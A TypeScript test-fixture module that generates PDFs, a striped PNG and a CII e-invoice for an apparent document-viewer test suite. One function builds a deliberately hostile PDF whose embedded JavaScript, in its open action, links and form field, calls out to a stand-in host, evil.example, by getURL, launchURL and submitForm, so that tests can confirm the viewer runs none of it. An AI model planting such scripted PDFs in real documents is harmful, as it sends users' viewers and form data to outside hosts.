/** Documents for the tests, generated from code: no binary fixture in the repository. Every call with other text gives other bytes (the server refuses the same bytes twice). */
import { crc32, deflateSync } from 'node:zlib';

/** A one-page PDF with the given lines of text in Helvetica (not embedded: the viewer loads its standard font data from its own origin). */
export function makePdf(lines: readonly string[]): Buffer {
  const escape = (text: string): string => text.replace(/[\\()]/gu, '\\$&').replace(/[^\x20-\x7e]/gu, (char) => `\\${char.charCodeAt(0).toString(8).padStart(3, '0')}`);
  const content = ['BT /F1 20 Tf 50 780 Td 26 TL', ...lines.map((line) => `(${escape(line)}) Tj T*`), 'ET', '0.8 w 50 120 m 545 120 l S', '0.9 0.9 1 rg 50 60 495 40 re f'].join('\n');
  const objects = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>',
    `<< /Length ${Buffer.byteLength(content, 'latin1')} >>\nstream\n${content}\nendstream`,
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>',
  ];
  let body = '%PDF-1.4\n';
  const offsets: number[] = [];
  objects.forEach((object, index) => {
    offsets.push(Buffer.byteLength(body, 'latin1'));
    body += `${index + 1} 0 obj\n${object}\nendobj\n`;
  });
  const xref = Buffer.byteLength(body, 'latin1');
  body += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((offset) => `${String(offset).padStart(10, '0')} 00000 n \n`).join('')}`;
  body += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(body, 'latin1');
}

/** A PDF with one page per entry, each with its lines of text in Helvetica (the text layer the rules read). */
export function makeMultiPagePdf(pages: readonly (readonly string[])[]): Buffer {
  const escape = (text: string): string => text.replace(/[\\()]/gu, '\\$&').replace(/[^\x20-\x7e]/gu, (char) => `\\${char.charCodeAt(0).toString(8).padStart(3, '0')}`);
  const contents = pages.map((lines) => ['BT /F1 20 Tf 50 780 Td 26 TL', ...lines.map((line) => `(${escape(line)}) Tj T*`), 'ET'].join('\n'));
  // 1 catalog, 2 pages, 3 font, then a page object and its content for every page.
  const objects: string[] = ['<< /Type /Catalog /Pages 2 0 R >>', `<< /Type /Pages /Kids [${pages.map((_, index) => `${4 + index * 2} 0 R`).join(' ')}] /Count ${pages.length} >>`, '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>'];
  contents.forEach((content, index) => {
    objects.push(`<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents ${5 + index * 2} 0 R /Resources << /Font << /F1 3 0 R >> >> >>`);
    objects.push(`<< /Length ${Buffer.byteLength(content, 'latin1')} >>\nstream\n${content}\nendstream`);
  });
  let body = '%PDF-1.4\n';
  const offsets: number[] = [];
  objects.forEach((object, index) => {
    offsets.push(Buffer.byteLength(body, 'latin1'));
    body += `${index + 1} 0 obj\n${object}\nendobj\n`;
  });
  const xref = Buffer.byteLength(body, 'latin1');
  body += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((offset) => `${String(offset).padStart(10, '0')} 00000 n \n`).join('')}`;
  body += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(body, 'latin1');
}

/**
 * A one-page PDF that tries everything a PDF can try: JavaScript in the document's OpenAction and its names tree, a link
 * annotation whose action runs JavaScript and one that opens an address, and a form field with an action. The scripts would
 * show an alert, set a flag on the page, and call out to `http://evil.example/`. The viewer must run none of it.
 */
export const SCRIPT_MARKER = 'MARIE-PDF-SCRIPT-RAN';
export function makeScriptedPdf(lines: readonly string[]): Buffer {
  const script = `app.alert('${SCRIPT_MARKER}'); this.getURL('http://evil.example/getURL'); app.launchURL('http://evil.example/launchURL'); this.submitForm('http://evil.example/submitForm'); event.target.ownerDocument.defaultView.__pdfScriptRan = true;`;
  const escape = (text: string): string => text.replace(/[\\()]/gu, '\\$&').replace(/[^\x20-\x7e]/gu, (char) => `\\${char.charCodeAt(0).toString(8).padStart(3, '0')}`);
  const content = ['BT /F1 20 Tf 50 780 Td 26 TL', ...lines.map((line) => `(${escape(line)}) Tj T*`), 'ET'].join('\n');
  const objects = [
    `<< /Type /Catalog /Pages 2 0 R /OpenAction 6 0 R /Names << /JavaScript << /Names [(init) 6 0 R] >> >> /AcroForm << /Fields [8 0 R] >> >>`,
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> /Annots [7 0 R 8 0 R 9 0 R] >>',
    `<< /Length ${Buffer.byteLength(content, 'latin1')} >>\nstream\n${content}\nendstream`,
    '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>',
    `<< /S /JavaScript /JS (${escape(script)}) >>`,
    `<< /Type /Annot /Subtype /Link /Rect [50 700 300 740] /Border [0 0 1] /A << /S /JavaScript /JS (${escape(script)}) >> >>`,
    `<< /Type /Annot /Subtype /Widget /FT /Tx /T (field) /Rect [50 640 300 680] /AA << /K << /S /JavaScript /JS (${escape(script)}) >> /F << /S /JavaScript /JS (${escape(script)}) >> >> >>`,
    `<< /Type /Annot /Subtype /Link /Rect [50 580 300 620] /Border [0 0 1] /A << /S /URI /URI (http://evil.example/uri) >> >>`,
  ];
  let body = '%PDF-1.7\n';
  const offsets: number[] = [];
  objects.forEach((object, index) => {
    offsets.push(Buffer.byteLength(body, 'latin1'));
    body += `${index + 1} 0 obj\n${object}\nendobj\n`;
  });
  const xref = Buffer.byteLength(body, 'latin1');
  body += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((offset) => `${String(offset).padStart(10, '0')} 00000 n \n`).join('')}`;
  body += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(body, 'latin1');
}

function chunk(type: string, data: Buffer): Buffer {
  const length = Buffer.alloc(4);
  length.writeUInt32BE(data.length);
  const body = Buffer.concat([Buffer.from(type, 'latin1'), data]);
  const crc = Buffer.alloc(4);
  crc.writeUInt32BE(crc32(body));
  return Buffer.concat([length, body, crc]);
}

/** A PNG of coloured stripes; `seed` changes the colours (and so the bytes). */
export function makePng(width: number, height: number, seed: number): Buffer {
  const rows: Buffer[] = [];
  for (let y = 0; y < height; y += 1) {
    const row = Buffer.alloc(1 + width * 3);
    for (let x = 0; x < width; x += 1) {
      const stripe = Math.floor(y / 16) % 2 === 0;
      row[1 + x * 3] = stripe ? (60 + seed * 37) % 256 : 235;
      row[2 + x * 3] = stripe ? (90 + x / 4 + seed * 11) % 256 : 235;
      row[3 + x * 3] = stripe ? 160 : 235;
    }
    rows.push(row);
  }
  const header = Buffer.alloc(13);
  header.writeUInt32BE(width, 0);
  header.writeUInt32BE(height, 4);
  header[8] = 8; // bit depth
  header[9] = 2; // RGB
  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk('IHDR', header),
    chunk('IDAT', deflateSync(Buffer.concat(rows))),
    chunk('IEND', Buffer.alloc(0)),
  ]);
}

/**
 * A small CII e-invoice (EN 16931, one line at 20 %, 100,00 net, 120,00 gross) written by hand for the tests. Another number gives other
 * bytes (the server refuses the same bytes twice).
 */
export function makeCiiXml(number: string): Buffer {
  return Buffer.from(
    `<?xml version="1.0" encoding="UTF-8"?>
<CrossIndustryInvoice xmlns="urn:un:unece:uncefact:data:standard:CrossIndustryInvoice:100" xmlns:a="urn:un:unece:uncefact:data:standard:ReusableAggregateBusinessInformationEntity:100" xmlns:u="urn:un:unece:uncefact:data:standard:UnqualifiedDataType:100">
  <ExchangedDocumentContext><a:GuidelineSpecifiedDocumentContextParameter><a:ID>urn:cen.eu:en16931:2017</a:ID></a:GuidelineSpecifiedDocumentContextParameter></ExchangedDocumentContext>
  <ExchangedDocument><a:ID>${number}</a:ID><a:TypeCode>380</a:TypeCode><a:IssueDateTime><u:DateTimeString format="102">20260610</u:DateTimeString></a:IssueDateTime></ExchangedDocument>
  <SupplyChainTradeTransaction>
    <a:IncludedSupplyChainTradeLineItem>
      <a:AssociatedDocumentLineDocument><a:LineID>1</a:LineID></a:AssociatedDocumentLineDocument>
      <a:SpecifiedTradeProduct><a:Name>Druckerpapier</a:Name></a:SpecifiedTradeProduct>
      <a:SpecifiedLineTradeAgreement><a:NetPriceProductTradePrice><a:ChargeAmount>50.00</a:ChargeAmount></a:NetPriceProductTradePrice></a:SpecifiedLineTradeAgreement>
      <a:SpecifiedLineTradeDelivery><a:BilledQuantity unitCode="C62">2</a:BilledQuantity></a:SpecifiedLineTradeDelivery>
      <a:SpecifiedLineTradeSettlement>
        <a:ApplicableTradeTax><a:TypeCode>VAT</a:TypeCode><a:CategoryCode>S</a:CategoryCode><a:RateApplicablePercent>20.00</a:RateApplicablePercent></a:ApplicableTradeTax>
        <a:SpecifiedTradeSettlementLineMonetarySummation><a:LineTotalAmount>100.00</a:LineTotalAmount></a:SpecifiedTradeSettlementLineMonetarySummation>
      </a:SpecifiedLineTradeSettlement>
    </a:IncludedSupplyChainTradeLineItem>
    <a:ApplicableHeaderTradeAgreement>
      <a:SellerTradeParty><a:Name>Papier Gamma GmbH</a:Name><a:PostalTradeAddress><a:PostcodeCode>1030</a:PostcodeCode><a:LineOne>Gammastraße 3</a:LineOne><a:CityName>Wien</a:CityName><a:CountryID>AT</a:CountryID></a:PostalTradeAddress><a:SpecifiedTaxRegistration><a:ID schemeID="VA">ATU33333333</a:ID></a:SpecifiedTaxRegistration></a:SellerTradeParty>
      <a:BuyerTradeParty><a:Name>Muster Fotografie e.U.</a:Name></a:BuyerTradeParty>
    </a:ApplicableHeaderTradeAgreement>
    <a:ApplicableHeaderTradeDelivery><a:ActualDeliverySupplyChainEvent><a:OccurrenceDateTime><u:DateTimeString format="102">20260608</u:DateTimeString></a:OccurrenceDateTime></a:ActualDeliverySupplyChainEvent></a:ApplicableHeaderTradeDelivery>
    <a:ApplicableHeaderTradeSettlement>
      <a:InvoiceCurrencyCode>EUR</a:InvoiceCurrencyCode>
      <a:ApplicableTradeTax><a:CalculatedAmount>20.00</a:CalculatedAmount><a:TypeCode>VAT</a:TypeCode><a:BasisAmount>100.00</a:BasisAmount><a:CategoryCode>S</a:CategoryCode><a:RateApplicablePercent>20.00</a:RateApplicablePercent></a:ApplicableTradeTax>
      <a:SpecifiedTradeSettlementHeaderMonetarySummation>
        <a:LineTotalAmount>100.00</a:LineTotalAmount><a:TaxBasisTotalAmount>100.00</a:TaxBasisTotalAmount>
        <a:TaxTotalAmount currencyID="EUR">20.00</a:TaxTotalAmount><a:GrandTotalAmount>120.00</a:GrandTotalAmount><a:DuePayableAmount>120.00</a:DuePayableAmount>
      </a:SpecifiedTradeSettlementHeaderMonetarySummation>
    </a:ApplicableHeaderTradeSettlement>
  </SupplyChainTradeTransaction>
</CrossIndustryInvoice>`,
    'utf8',
  );
}
